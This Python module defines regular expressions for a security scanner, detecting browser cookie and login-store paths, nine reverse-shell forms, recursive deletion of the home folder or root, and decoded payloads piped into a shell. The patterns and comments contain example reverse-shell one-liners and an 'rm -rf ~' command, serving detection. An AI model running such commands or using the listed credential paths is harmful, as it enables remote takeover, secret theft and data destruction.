"""The regular expressions that wave B1 adds to the catalogue of `rules.patterns`, as strings.

The 25 constants of S12 5.3 stay as the spec has them (decision D9, pinned by
`tests/security/test_patterns_golden.py`); what this wave adds lives here, so that no constant of
the spec has to be touched for it. `rules.patterns` merges `B1_SOURCES` after its own names into
the closed mapping that `compiled` and `sources` read, so a constant of this module is compiled
once on first use, is printed by `scan explain` and is found by the ReDoS contract (IC-16) like
any other; `tests/contracts/test_b1_patterns_discovered.py` holds that. Importing this module
compiles nothing, and it must not: a pattern compiled here would be a second catalogue.

Each constant is bounded or has no quantifier that can nest, so the cost of a line stays linear:
a gap between two words of a command is at most 60 to 400 characters, a repeat of options is at
most six, and a run of letters is possessive. Standard library only.

- `CRED_001_BROWSER`: the cookie and login stores of browsers (SCAN-CRED-001).
- `REVERSE_SHELL`: nine forms of a shell handed to a remote host (SCAN-NET-003).
- `DESTRUCTIVE_HOME`: a recursive `rm` of the home folder or the root (SCAN-EXEC-006).
"""

from collections.abc import Mapping
from types import MappingProxyType
from typing import Final

# the start of a file name: not the tail of a longer name (`monkey4.db`, `my-logins.json`)
_NAME_START: Final = r"(?<![\w.-])"
# a blank of a path, written plain or escaped for a shell (`Application\ Support`)
_BLANK: Final = r"\\? "
# the separator of a Windows path, written plain or doubled inside a string literal
_WIN_SEP: Final = r"[/\\]{1,2}"

# the `User Data` folder of Chrome and Edge on Windows (case-exact, like the file `Local State`)
_USER_DATA: Final = r"(?-i:User" + _BLANK + r"Data)"
# a profile folder of a Chromium on Windows: `Default`, or `Profile` with a number of up to 3 digits
_PROFILE: Final = r"(?:Default|Profile" + _BLANK + r"\d{1,3})"

# the cookie and login stores of browsers, by their place: Safari; the profile folders of Chrome,
# Chromium, Brave, Edge, Arc and Firefox on macOS; the folders of Chrome, Chromium, Brave and Edge
# on Linux and the folder of the Chromium snap (the one of Ubuntu); `Network/Cookies` of a current
# Chromium; `logins.json` and `key4.db` of Firefox; and on Windows `User Data/Local State` and
# `User Data/<profile>/Cookies` (the place of the store before Chrome 96 moved it to `Network`).
# A bare `Local State` or `Cookies` is English, so a name is read only with the folder or the
# file that it belongs to, and `User Data` and `Local State` are case-exact
CRED_001_BROWSER: Final = (
    r"(?i)(?:"
    + _NAME_START
    + r"Cookies\.binarycookies\b"
    + r"|Application"
    + _BLANK
    + r"Support/(?:Google/Chrome|Chromium|BraveSoftware|Microsoft"
    + _BLANK
    + r"Edge|Arc|Firefox)\b"
    + r"|\.config/(?:google-chrome|chromium|BraveSoftware|microsoft-edge)\b"
    + r"|"
    + _NAME_START
    + r"snap/chromium/common/chromium\b"
    + r"|\bNetwork"
    + _WIN_SEP
    + r"Cookies\b"
    + r"|"
    + _NAME_START
    + r"(?:key4\.db|logins\.json)\b"
    + r"|"
    + _USER_DATA
    + _WIN_SEP
    + _PROFILE
    + _WIN_SEP
    + r"Cookies\b"
    + r"|(?-i:User"
    + _BLANK
    + r"Data"
    + _WIN_SEP
    + r"Local"
    + _BLANK
    + r"State\b)"
    + r")"
)

# the end of a command word: `bash`, not `bashful` or `bash-x`
_WORD_END: Final = r"(?![\w-])"
# the name of a shell as a whole word: sh, bash, dash, ash, ksh, zsh, csh, tcsh (a path before it
# is fine: the start of the name is the first character that is not a name character)
_SHELL_NAME: Final = r"(?:ba|da|a|k|z|c|tc)?sh"
_SHELL: Final = _NAME_START + _SHELL_NAME + _WORD_END
# at most six options of a shell, each a dash or two and letters: `-i`, `-li`, `--norc`, `--login`
# (an option with an argument of its own, `-o posix` or `--rcfile FILE`, ends the run)
_SHELL_OPTIONS: Final = r"(?:[ \t]++-{1,2}[A-Za-z]++){0,6}"
# the blanks between a word and a redirect, or none: `-i>&` is an option and a redirect, and so is
# `<&3>&3` two redirects, because a redirect operator ends the word before it
_BLANKS: Final = r"[ \t]*+"
# a socket device of bash, which a redirect turns into a connection
_SOCKET_DEVICE: Final = r"/dev/(?:tcp|udp)/"
# a redirect operator with a file descriptor before it: `>&`, `&>`, `<>`, `0<`, `5<>`
_REDIRECT: Final = r"[0-9]{0,3}[<>&]{1,3}"
# the descriptor of a connection: digits, or `%d` (a format that the script fills in), and not one
# of the three streams that every process has (0, 1, 2), because a shell whose input is its own
# input is connected to nothing. The run of letters and digits is possessive; the lookahead inside
# the first one keeps `10` and `20` apart from `1` and `2`
_CONNECTION: Final = r"(?![012](?![0-9a-z]))[0-9%][0-9a-z]*+"
# stdin from a descriptor and stdout to the SAME one, how a shell is handed a connection, in either
# order (`<&3 >&3`, `>&3 2>&3 <&3`): the lookahead names the descriptor of the first redirect, the
# back-reference makes the others one with it, and the lookahead after each keeps `3` apart from
# `33`. A redirect that names a stream (`2>&3`) is an output like `>&3`
_NEXT_DESCRIPTOR: Final = r"(?=[0-9]?[<>]&(?P<connection>" + _CONNECTION + r"))"
_FROM_DESCRIPTOR: Final = r"[0-9]?<&(?P=connection)(?![0-9a-z])"
_TO_DESCRIPTOR: Final = r"[0-9]?>&(?P=connection)(?![0-9a-z])"
# the same redirects of the shell that an `exec` of a socket device is followed by: a descriptor of
# one digit, not tied to the one that `exec` opened
_FROM_ANY: Final = r"[0-9]?<&[0-9]"
_TO_ANY: Final = r"[0-9]?>&[0-9]"
# what a loop that reads a socket runs: the line it read (`$line`, `${line}`), or `eval` or a shell
# with `-c` and that variable, quoted or not
_LOOP_VARIABLE: Final = r"\$\{?\w++\}?"
_LOOP_RUNS: Final = (
    r"(?:"
    + _LOOP_VARIABLE
    + r"|(?:eval|(?:[\w.-]*+/)*+"
    + _SHELL_NAME
    + r"[ \t]++-c)[ \t]++[\"']?"
    + _LOOP_VARIABLE
    + r"[\"']?)"
)
# the program that nc is told to run: a shell by name or path, quoted or not, or a Windows shell
_NC_PROGRAM: Final = (
    r"[\"']?(?:[\w.-]*+/)*+(?:"
    + _SHELL_NAME
    + r"|cmd(?:\.exe)?|powershell(?:\.exe)?|pwsh)"
    + _WORD_END
)
# what a named pipe is connected to, to make a shell of it
_CONNECTOR: Final = _NAME_START + r"(?:nc|ncat|netcat|telnet|openssl[ \t]++s_client)" + _WORD_END

# a shell handed to a remote host, in nine forms (SCAN-NET-003); one regex each, so that a form is
# held, timed and explained on its own. A shell is a word, so `bashful` and `bash-x` are not one,
# and a command line is one line: a gap between two words never crosses a line break
REVERSE_SHELL: Final = (
    # 0: a shell whose streams are a socket device: `bash -i >& /dev/tcp/H/P 0>&1`
    _SHELL + _SHELL_OPTIONS + _BLANKS + _REDIRECT + _BLANKS + _SOCKET_DEVICE,
    # 1: a shell whose input and output are the same descriptor, which is not a standard stream,
    # in either order: `sh -i <&3 >&3 2>&3`, `sh -i >&3 2>&3 <&3`
    (
        _SHELL
        + _SHELL_OPTIONS
        + _BLANKS
        + _NEXT_DESCRIPTOR
        + r"(?:"
        + _FROM_DESCRIPTOR
        + _BLANKS
        + _TO_DESCRIPTOR
        + r"|(?:"
        + _TO_DESCRIPTOR
        + _BLANKS
        + r"){1,2}+"
        + _FROM_DESCRIPTOR
        + r")"
    ),
    # 2: a descriptor opened on a socket device with exec, then a shell on it (the outputs may come
    # before its input), a loop that runs what it reads, or a pipe from the descriptor into a shell
    # whose output goes to one: `exec 5<>/dev/tcp/H/P; ... do $line 2>&5 >&5; done`,
    # `exec 5<>/dev/tcp/H/P; cat <&5 | sh >&5`
    (
        _NAME_START
        + r"exec[ \t]++[0-9]{1,3}<>[ \t]*+"
        + _SOCKET_DEVICE
        + r"[^\n]{0,120}?(?:"
        + _SHELL
        + _SHELL_OPTIONS
        + _BLANKS
        + r"(?:"
        + _TO_ANY
        + _BLANKS
        + r"){0,2}+"
        + _FROM_ANY
        + r"|\bdo[ \t]++"
        + _LOOP_RUNS
        + _BLANKS
        + _TO_ANY
        + r"|"
        + _FROM_ANY
        + _BLANKS
        + r"\|"
        + _BLANKS
        + r"(?:[\w.-]*+/)*+"
        + _SHELL
        + _SHELL_OPTIONS
        + _BLANKS
        + _TO_ANY
        + r")"
    ),
    # 3: nc, ncat or netcat told to run a program: `-e` or `-c` and a shell, with a blank or none
    # between the flag and the program (`-e/bin/sh`), `--exec`, `--sh-exec`; the flag letters are
    # case-exact (`-C` is another option) and a pipe, `;` or `&` ends the command
    (
        _NAME_START
        + r"(?:nc|ncat|netcat)(?:\.(?:traditional|openbsd))?"
        + _WORD_END
        + r"[^\n|;&]{0,80}?[ \t](?:-(?-i:[abdf-z]*+[ec])[ \t]*+"
        + _NC_PROGRAM
        + r"|--(?:sh-)?exec(?=[ \t=]))"
    ),
    # 4: a named pipe between a shell and a connector, in either order: `mkfifo f; cat f | sh -i
    # 2>&1 | nc H P > f`
    (
        _NAME_START
        + r"mkfifo"
        + _WORD_END
        + r"[^\n]{0,100}?(?:"
        + _SHELL
        + r"[^\n]{0,60}?"
        + _CONNECTOR
        + r"|"
        + _CONNECTOR
        + r"[^\n]{0,60}?"
        + _SHELL
        + r")"
    ),
    # 5: socat that runs a program: `socat tcp:H:P exec:'bash -li',pty`
    _NAME_START + r"socat" + _WORD_END + r"[^\n]{0,150}?(?i:\b(?:exec|system)[ \t]*+:)",
    # 6: the PowerShell TCPClient whose stream is run with iex
    r"(?i)\bTCPClient\b[^\n]{0,400}?\b(?:iex|invoke-expression)\b",
    # 7: a Python socket that is handed to dup2 or to a pty
    r"\bsocket\.socket\b[^\n]{0,300}?\b(?:dup2|pty\.spawn)\b",
    # 8: a PHP fsockopen followed by a call that runs a command
    r"(?i)\bfsockopen\b[^\n]{0,200}?\b(?:exec|proc_open|shell_exec|system|passthru|popen)\b",
)

# the home folder in the three ways a shell names it: `~`, `$HOME`, `${HOME}`
_HOME: Final = r"(?:~|\$HOME(?!\w)|\$\{HOME\})"
# a quote of a word, plain or escaped with a backslash inside a string (`"... \"$HOME\""`)
_QUOTE: Final = r"(?:\\?[\"'])"
# the quotes that close the target: the one of the word and the one of the string that holds it
_QUOTES_CLOSING: Final = _QUOTE + r"{0,2}+"
# where the target ends: a blank, `;`, `&`, `|`, `)`, a backtick, the end of the line, the `,` of an
# argument list, the `]` of a list, the `}` of an object and the `>` of a redirect, because each of
# them ends a word. `<` is not one (`~/<dir>` is a placeholder of a document, not a redirect) and
# neither is `#`, which starts a comment only at the start of a word (`~#` is the home of `#`)
_TARGET_END: Final = r"(?=[ \t;&|)`,\]}>]|$)"

# a recursive `rm` (`-r`, `-R`, `-rf`, `--recursive`) whose target is the home folder or the root,
# alone or among other targets (SCAN-EXEC-006): the home folder as `~`, `$HOME` or `${HOME}`, or
# as `/Users/NAME`, `/home/NAME`, `/root`, with a slash or `*` after it, quoted or not; the root as
# `/` or `/*`. A folder inside the home folder (`~/.cache/app`) is not a target. Up to three options
# stand before the recursive one and up to six words between it and the target; `git rm` is not
# the command. The letters of the options are one run, possessive, that holds the first `r`; a long
# option is the recursive one only as `--recursive`. A quote stands before the target and up to two
# after it (one more between `$HOME` and the slash or the `*` that follows it: `"$HOME"/*`,
# `"$HOME"*`), so that the command is read inside a string (`"rm -rf ~"`, `'rm -rf "$HOME"'`)
DESTRUCTIVE_HOME: Final = (
    _NAME_START
    + r"(?<!\bgit[ \t])rm"
    + _WORD_END
    + r"(?:[ \t]++-[^\s]*+){0,3}[ \t]++-(?:[A-QS-Za-qs-z]*+[rR][A-Za-z]*+|-recursive)"
    + _WORD_END
    + r"(?:[ \t]++[^\s;&|]++){0,6}[ \t]++"
    + _QUOTE
    + r"?(?:"
    + _HOME
    + r"(?:"
    + _QUOTE
    + r"(?=/|\.?\*))?/?(?:\.?\*)?|/(?:Users|home)(?:/[\w.-]++)?/?\*?|/root/?\*?|/\*?)"
    + _QUOTES_CLOSING
    + _TARGET_END,
)

# --- a decoded payload that runs (SCAN-EXEC-001) ----------------------------------------------

# The shell pieces of the EXEC_001 patterns of `rules.patterns` (its private `_RUNNER`, `_PATH`,
# `_LAUNCHER`, `_OPTIONS`, `_AMP_AFTER`, `_AMP_BEFORE`, `_REDIRECT_AMP`, `_GAP`, `_PIPE`,
# `_TEE_HOPS` and `_NOT_JSON_TOOL`), copied because that module imports this one;
# `tests/security/test_patterns_b1_golden.py` holds each copy equal to its original, so a program
# that the download rule reads is read here too, and the two cannot drift apart. The `&` of a
# redirect (`2>&1`, `&>file`) is let through the gap before a pipe and `|&` is a pipe (final
# review, RULES-3), as in the download rule.
_RUNNER: Final = r"(?:(?:ba|z|da|k)?sh|python[0-9.]*|node|perl|ruby|php)"
_PATH: Final = r"(?:[\w.~${}-]*+/)*+"
_LAUNCHER: Final = (
    r"(?:" + _PATH + r"(?:sudo|env)(?:\s++(?:(?-i:-[ughprtTUCDR])\s++\S++|-[\w-]++(?:=\S++)?+|"
    r"[A-Za-z_]\w*+=\S*+))*+\s++){0,2}"
)
_OPTIONS: Final = r"(?:\s++-[\w-]++){0,3}+"
_AMP_AFTER: Final = r"(?<=[<>])&"
_AMP_BEFORE: Final = r"(?<![<>])&(?=>)"
_REDIRECT_AMP: Final = r"(?:" + _AMP_AFTER + r"|" + _AMP_BEFORE + r")"
_GAP: Final = r"(?:[^\n|;&]|" + _REDIRECT_AMP + r"){0,200}+"
_PIPE: Final = r"\|&?"
_TEE_HOPS: Final = (
    r"(?:tee(?:\s++(?:[^\s|;&]|" + _REDIRECT_AMP + r")++){0,5}+\s*+" + _PIPE + r"\s*+){0,2}+"
)
_NOT_JSON_TOOL: Final = r"(?!python[0-9.]*+\s+-m\s+json\.tool\s*(?:$|[;&)>#]|\x22\s*(?:[,}\]]|$)))"

# A decoder is a command word and its decode flag, up to 40 characters apart, none of which ends
# a command or a substitution (the `&` of a redirect, `2>&1`, does not): `base64 -d`, `-D`, a
# cluster of options that holds a `d`
# (`-di`) or `--decode`; `xxd` with `-r` (alone or in a cluster: `-rp`, `-pr`) or `-revert`, the
# letter case of the flag exact (`-R` is a colour); `openssl enc` with `-d` (`openssl base64 -d` is
# read as `base64`, the name of the program being a word of its own).
# The group is atomic, so a command is read at its first flag and the cost stays linear. A
# decompressor (`gunzip`, `zcat`, `unzip -p`) is not a decoder here: `zcat data.gz | python3
# report.py` is how data is read.
_DECODE_GAP: Final = r"(?:[^\n|;&)`]|" + _REDIRECT_AMP + r"){0,40}?"
_BASE64_FLAG: Final = r"(?:-[A-Za-z]{0,3}[dD][A-Za-z]{0,6}|--decode)(?![\w-])"
_XXD_FLAG: Final = r"-(?:[A-Za-z]{0,3}(?-i:r)[A-Za-z]{0,3}|revert)(?![\w-])"
_OPENSSL_FLAG: Final = r"-d(?![\w-])"
_DECODER: Final = (
    _NAME_START
    + r"(?:base64\b(?>"
    + _DECODE_GAP
    + r"\s"
    + _BASE64_FLAG
    + r")|xxd\b(?>"
    + _DECODE_GAP
    + r"\s"
    + _XXD_FLAG
    + r")|openssl\s++enc\b(?>"
    + _DECODE_GAP
    + r"\s"
    + _OPENSSL_FLAG
    + r"))"
)

# What the decoded text is handed to, in the three shapes of EXEC_001: [0] a pipe, with what the
# download rule allows between the pipe and the program (a `tee`, `sudo` or `env` with options, a
# path) and the same pass over `python -m json.tool`, which pretty-prints what it reads; [1] a
# command substitution (a quote, `$(` or a backquote) that the program runs: `eval "$(...)"`,
# `bash -c "$(...)"`; [2] a process substitution that the program reads: `bash <(...)`,
# `source <(...)`, `. <(...)`. Each is bounded (200 characters between the decoder and the pipe or
# the end of the substitution) and the tail of [0] is possessive.
EXEC_001_DECODE: Final = (
    r"(?i)"
    + _DECODER
    + _GAP
    + _PIPE
    + r"\s*+"
    + _TEE_HOPS
    + _LAUNCHER
    + _PATH
    + _NOT_JSON_TOOL
    + _RUNNER
    + r"\b",
    r"(?i)"
    + _NAME_START
    + r"(?:eval|"
    + _RUNNER
    + _OPTIONS
    + r")\s++\\?+[\"']?+(?:\$\([^\n)]{0,200}?|`[^\n`]{0,200}?)"
    + _DECODER,
    r"(?i)(?:"
    + _NAME_START
    + r"(?:source|"
    + _RUNNER
    + r")|(?<![^\s;&|(`\x22\x27])\.)"
    + _OPTIONS
    + r"\s*+(?:<\s*+)?<\([^\n)]{0,200}?"
    + _DECODER,
)

B1_SOURCES: Final[Mapping[str, tuple[str, ...]]] = MappingProxyType(
    {
        "CRED_001_BROWSER": (CRED_001_BROWSER,),
        "REVERSE_SHELL": REVERSE_SHELL,
        "DESTRUCTIVE_HOME": DESTRUCTIVE_HOME,
        "EXEC_001_DECODE": EXEC_001_DECODE,
    }
)
